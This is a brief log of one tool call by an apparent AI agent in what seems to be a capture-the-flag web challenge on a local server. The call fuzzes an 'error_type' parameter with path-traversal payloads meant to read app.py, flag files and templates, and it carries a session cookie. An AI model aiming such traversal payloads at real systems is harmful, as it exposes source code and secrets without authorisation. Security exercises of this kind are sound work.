# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"concurrent":3,"fuzztag":true,"headers":{"Cookie":"session=eyJ1c2VyX2lkIjoxfQ.aw10zQ.n_0k-waIJORKlXSdcrERBOUhfY4; HttpOnly; Path=/"},"keyword":"flag|root|Internal Server|def ","max-requests":8,"query":{"error_message":"test","error_type":"{{params(t)}}"},"url":"http://127.0.0.1:32820/error","variables":{"t":["../templates/flag.html","../app.py","../flag.txt","../flag","../static/flag.txt","../templates/not_implemented.html/../flag.html","../loan_details.html","../templates/404.html"]}},"identifier":"traverse_app_dir"}
```

